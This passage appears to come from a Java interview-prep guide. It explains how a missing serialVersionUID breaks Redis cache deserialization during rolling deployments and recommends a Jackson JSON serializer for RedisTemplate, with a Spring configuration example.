💡 **Real-world Insight:** For build tools and IDEs, checking modification times is how incremental compilation decides which files to recompile. `BasicFileAttributes.lastModifiedTime()` is more efficient when you need multiple attributes — it avoids multiple system calls per file.

---

**Q: Your team uses `Serializable` for caching objects in Redis via Java serialization. During a release, deserialization breaks across the cluster. Root cause and long-term fix?**

**Root cause:** Class was modified (field added/removed/renamed) and `serialVersionUID` wasn't declared. Auto-computed UID changed → `InvalidClassException`.

**Immediate fix:** Declare `serialVersionUID` on all cached classes and redeploy.

**Long-term fix:** Stop using Java serialization for cross-service/cross-version caches.

```java
// Replace Java serialization with Jackson for Redis
@Bean
public RedisTemplate<String, Object> redisTemplate(RedisConnectionFactory factory) {
    RedisTemplate<String, Object> template = new RedisTemplate<>();
    template.setConnectionFactory(factory);

    // Use Jackson instead of Java serialization
    ObjectMapper mapper = new ObjectMapper()
        .configure(DeserializationFeature.FAIL_ON_UNKNOWN_PROPERTIES, false)
        .registerModule(new JavaTimeModule());

    GenericJackson2JsonRedisSerializer serializer =
        new GenericJackson2JsonRedisSerializer(mapper);

    template.setDefaultSerializer(serializer);
    return template;
}
```

**Why JSON is better here:**
- Human-readable (debugging is easier)
- Forward/backward compatible with `FAIL_ON_UNKNOWN_PROPERTIES = false`
- No JVM-specific binary format — polyglot services can read the cache
- No deserialization attack surface

💡 **Real-world Insight:** Major companies (Netflix, LinkedIn) moved from Java serialization to Protobuf or JSON for inter-service caching precisely because of rolling deployment compatibility issues.

---
